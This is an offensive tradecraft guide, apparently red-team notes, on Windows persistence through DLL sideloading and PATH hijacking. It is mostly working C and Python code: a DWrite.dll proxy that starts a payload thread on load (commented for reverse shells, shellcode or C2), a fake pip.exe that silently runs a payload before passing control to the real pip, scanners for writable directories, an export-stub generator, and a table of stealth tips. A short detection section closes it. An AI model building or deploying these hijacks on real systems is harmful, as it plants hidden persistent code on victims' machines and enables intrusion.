# Filesystem-Based Persistence: DLL Sideloading & PATH Hijacking

## Overview

Filesystem persistence techniques exploit Windows DLL search order or writable PATH directories to load malicious DLLs or replace legitimate executables.

- **MITRE ATT&CK**: T1574.001 (DLL Sideloading), T1574.007 (PATH Interception)
- **Privilege**: Standard User (typically — depends on target location)
- **Trigger**: When a legitimate application loads the hijacked DLL or executable

## Technique 1: DLL Sideloading (DWrite Proxy Example)

A legitimate application loads `DWrite.dll` from its own directory before searching System32. By placing a proxy DLL in that directory, our code runs when the app loads.

**How it works:**
1. Use Procmon to find apps that load a DLL from a writable directory
2. Create a proxy DLL with the same name
3. Forward all original exports to the real System32 DLL
4. Add payload to `DllMain`

### DWrite.dll Proxy DLL (C implementation)

```c
// DllMain.c — DWrite.dll proxy with forwarding
#include <Windows.h>
#include <WtsApi32.h>
#include <strsafe.h>
#include <stdio.h>
#include "DWrite.h"   // Forward declarations

#pragma comment(lib, "Wtsapi32.lib")

// Export forwarding via .def file
// DWrite.def:
//   EXPORTS
//     DWriteCreateFactory = C:\Windows\System32\DWrite.DWriteCreateFactory @1

static HANDLE g_hMutex = NULL;

// Process fingerprint for target identification (optional — run only in specific processes)
static ULONGLONG GetProcessFingerprint(IN LPCSTR szExePath) {
    CHAR        szVolumePath[MAX_PATH]  = { 0 };
    DWORD       dwVolumeSerial          = 0;
    LPCSTR      pszExeName              = NULL;
    ULONGLONG   ullHash                 = 0;

    if (!GetVolumePathNameA(szExePath, szVolumePath, MAX_PATH)) return 0;
    GetVolumeInformationA(szVolumePath, NULL, 0, &dwVolumeSerial, NULL, NULL, NULL, 0);

    pszExeName = PathFindFileNameA(szExePath);
    // Hash = CRC32(exeName) XOR volumeSerial
    for (DWORD i = 0; pszExeName[i]; i++)
        ullHash ^= (ULONGLONG)pszExeName[i] << (i % 8);
    ullHash ^= dwVolumeSerial;
    return ullHash;
}

static DWORD WINAPI PayloadThread(LPVOID lpParam) {
    // Mutex to prevent multiple instances
    g_hMutex = CreateMutexW(NULL, TRUE, L"Global\\DWriteProxy_{YOURNAME}");
    if (GetLastError() == ERROR_ALREADY_EXISTS) return 0;

    // Your payload here
    // Example: spawn reverse shell, load shellcode, establish C2

    CloseHandle(g_hMutex);
    return 0;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason, LPVOID lpReserved) {
    switch (ul_reason) {
        case DLL_PROCESS_ATTACH:
            DisableThreadLibraryCalls(hModule);
            CreateThread(NULL, 0, PayloadThread, NULL, 0, NULL);
            break;
        case DLL_PROCESS_DETACH:
            if (g_hMutex) CloseHandle(g_hMutex);
            break;
    }
    return TRUE;
}
```

### DWrite.def — Export Forwarding

```
; DWrite.def
LIBRARY "DWrite"
EXPORTS
    DWriteCreateFactory = C:\Windows\System32\DWrite.DWriteCreateFactory @1
```

### Finding DLL Sideloading Opportunities with Procmon

```
Filter in Process Monitor:
  Operation   = "CreateFile" or "Load Image"
  Path        = contains ".dll"
  Result      = "NAME NOT FOUND"
  Path        = NOT contains "System32"

→ These are DLLs the app tried to load from app directory but didn't find
→ If the app directory is user-writable → sideloading opportunity
```

### Python Script: ParseProcmonOutputForDllSideloading.py

Automates Procmon CSV output analysis to find sideloading opportunities:

```python
# ParseProcmonOutputForDllSideloading.py
# Usage: export Procmon output to CSV, then:
# python ParseProcmonOutputForDllSideloading.py procmon_output.csv

# What it does:
# 1. Parses each row for "NAME NOT FOUND" DLL loads
# 2. Filters to only user-writable directories
# 3. Outputs: Process | DLL Name | Directory | Writable?

import csv
import os
import sys

def check_writable(path):
    try:
        test_file = os.path.join(path, ".write_test")
        with open(test_file, 'w') as f: f.write("")
        os.remove(test_file)
        return True
    except: return False

def parse_procmon(csv_file):
    opportunities = []
    with open(csv_file, 'r', encoding='utf-8-sig') as f:
        reader = csv.DictReader(f)
        for row in reader:
            if row.get('Result') == 'NAME NOT FOUND' and '.dll' in row.get('Path','').lower():
                dll_dir = os.path.dirname(row['Path'])
                writable = check_writable(dll_dir)
                if writable:
                    opportunities.append({
                        'process': row.get('Process Name'),
                        'dll': os.path.basename(row['Path']),
                        'dir': dll_dir,
                    })
    return opportunities

if __name__ == '__main__':
    results = parse_procmon(sys.argv[1])
    for r in results:
        print(f"[+] {r['process']} -> {r['dll']} in {r['dir']}")
```

---

## Technique 2: PATH Hijacking (FakePip Example)

When a user types `pip` in a terminal, Windows searches PATH directories in order. If a writable directory appears before the real Python Scripts folder in PATH, a fake `pip.exe` placed there executes first.

**FakePip pattern**: The fake `pip.exe` runs the payload, then forwards all arguments to the real `pip.exe`.

### FakePip.c Implementation

```c
#include <Windows.h>
#include <shlwapi.h>
#include <strsafe.h>
#include <stdio.h>

#pragma comment(lib, "shlwapi.lib")

// REAL_PIP_RELATIVE: path to real pip, relative to our fake pip's directory
// e.g., if fake pip is in C:\Users\user\bin\ and real pip is in
// C:\Python\Scripts\pip.exe, set accordingly
#define REAL_PIP_RELATIVE L"Scripts\\pip.exe"  // Adjust as needed

// Get real pip path (relative to our module directory)
static BOOL GetRealPipPath(OUT PWCHAR pszBuffer, IN DWORD dwLen) {
    WCHAR szModulePath[MAX_PATH] = { 0 };
    GetModuleFileNameW(NULL, szModulePath, MAX_PATH);
    PathRemoveFileSpecW(szModulePath);       // Remove our executable name
    PathCombineW(pszBuffer, szModulePath, REAL_PIP_RELATIVE);
    return (GetFileAttributesW(pszBuffer) != INVALID_FILE_ATTRIBUTES);
}

// Build command line forwarding all args to real pip
static PWCHAR BuildForwardedCmdLine(IN PCWSTR pszRealPip) {
    PWCHAR pszOrigCmdLine   = GetCommandLineW();
    PWCHAR pszArgs          = PathGetArgsW(pszOrigCmdLine);  // Arguments after exe name
    SIZE_T cbLen            = (lstrlenW(pszRealPip) + lstrlenW(pszArgs) + 10) * sizeof(WCHAR);
    PWCHAR pszCmdLine       = (PWCHAR)HeapAlloc(GetProcessHeap(), 0, cbLen);

    // Build: "C:\real\pip.exe" <original args>
    StringCchPrintfW(pszCmdLine, cbLen / sizeof(WCHAR), L"\"%s\" %s", pszRealPip, pszArgs);
    return pszCmdLine;
}

int wmain(void) {
    WCHAR   szRealPip[MAX_PATH]     = { 0 };
    PWCHAR  pszCmdLine              = NULL;
    STARTUPINFOW si                 = { sizeof(si) };
    PROCESS_INFORMATION pi          = { 0 };

    // === Run our payload first (silently) ===
    RunPayloadSilently();
    // =========================================

    // Forward to real pip
    if (!GetRealPipPath(szRealPip, MAX_PATH)) {
        // Real pip not found — just exit silently
        return 0;
    }

    pszCmdLine = BuildForwardedCmdLine(szRealPip);
    if (pszCmdLine) {
        if (CreateProcessW(szRealPip, pszCmdLine, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi)) {
            WaitForSingleObject(pi.hProcess, INFINITE);
            DWORD dwExitCode = 0;
            GetExitCodeProcess(pi.hProcess, &dwExitCode);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            HeapFree(GetProcessHeap(), 0, pszCmdLine);
            return (int)dwExitCode;
        }
        HeapFree(GetProcessHeap(), 0, pszCmdLine);
    }
    return 0;
}
```

---

## Technique 3: Finding Writable PATH Directories (VulnPathEnvScanner)

Enumerate all directories in PATH and check which are user-writable without admin:

```c
// VulnPathEnvScanner — scans PATH environment variable for writable dirs
// Outputs JSON with: path, writable, exists, in_system_dirs

#include <Windows.h>
#include <stdio.h>

#define MAX_PATH_ENV 32768

typedef struct _PATH_ENTRY {
    WCHAR   szPath[MAX_PATH];
    BOOL    bExists;
    BOOL    bUserWritable;
    BOOL    bSystemDir;     // Is it in System32, Windows, etc.?
} PATH_ENTRY;

static BOOL IsUserWritable(IN LPCWSTR pszPath) {
    WCHAR szTestFile[MAX_PATH] = { 0 };
    PathCombineW(szTestFile, pszPath, L".write_test_tmp");
    HANDLE hFile = CreateFileW(szTestFile, GENERIC_WRITE, 0, NULL,
        CREATE_NEW, FILE_FLAG_DELETE_ON_CLOSE, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return FALSE;
    CloseHandle(hFile);
    return TRUE;
}

void ScanPathEnvironment(void) {
    WCHAR szPathEnv[MAX_PATH_ENV] = { 0 };
    DWORD dwLen = GetEnvironmentVariableW(L"PATH", szPathEnv, MAX_PATH_ENV);
    if (!dwLen) return;

    PWCHAR pszToken = wcstok(szPathEnv, L";");
    while (pszToken) {
        PATH_ENTRY entry = { 0 };
        StringCchCopyW(entry.szPath, MAX_PATH, pszToken);
        DWORD dwAttr = GetFileAttributesW(entry.szPath);
        entry.bExists = (dwAttr != INVALID_FILE_ATTRIBUTES) &&
                        (dwAttr & FILE_ATTRIBUTE_DIRECTORY);
        if (entry.bExists)
            entry.bUserWritable = IsUserWritable(entry.szPath);

        // Check if system directory
        WCHAR szSystem[MAX_PATH] = { 0 };
        GetSystemDirectoryW(szSystem, MAX_PATH);
        entry.bSystemDir = (wcsnicmp(entry.szPath, szSystem, 3) == 0);  // Same drive root check

        if (entry.bExists && entry.bUserWritable) {
            wprintf(L"[VULNERABLE] %s\n", entry.szPath);
        }

        pszToken = wcstok(NULL, L";");
    }
}
```

---

## Python: ForwardedFunctions.py (Export Stub Generator)

Generates C/Rust forwarding stubs for all exports of a target DLL:

```python
# ForwardedFunctions.py — generate DLL export forwarding code
# Requires: pefile (pip install pefile)
# Usage: python ForwardedFunctions.py target.dll [output_format]

import pefile
import sys

def generate_def_forwarding(dll_path, original_dll_name):
    pe = pefile.PE(dll_path)
    exports = []
    if hasattr(pe, 'DIRECTORY_ENTRY_EXPORT'):
        for exp in pe.DIRECTORY_ENTRY_EXPORT.symbols:
            if exp.name:
                name = exp.name.decode()
                exports.append(f"    {name} = {original_dll_name}.{name} @{exp.ordinal}")
    return exports

if __name__ == '__main__':
    dll_path = sys.argv[1]
    orig_name = sys.argv[2] if len(sys.argv) > 2 else "OriginalDll"
    exports = generate_def_forwarding(dll_path, orig_name)
    print(f"LIBRARY \"{dll_path.split('\\\\')[-1].replace('.dll','')}\"")
    print("EXPORTS")
    for line in exports:
        print(line)
```

---

## Stealth Tips

| Technique | Tip |
|-----------|-----|
| DLL Sideloading | Use target app's own directory; forward all real exports |
| PATH Hijacking | Name fake binary identically to real one (pip.exe, python.exe) |
| DllMain payload | Spawn thread immediately, don't block DllMain return |
| Mutex | Use named mutex to prevent multiple payload instances |
| Payload path | Copy payload to temp or user AppData, not the DLL location |

## Detection Notes

- Sysmon Event ID 7: DLL loaded from unusual path
- Process Monitor: unexpected DLL path for known process
- PATH inspection: `$env:PATH` in PowerShell to list directories in order
- Writable directories early in PATH are a common finding in privilege escalation
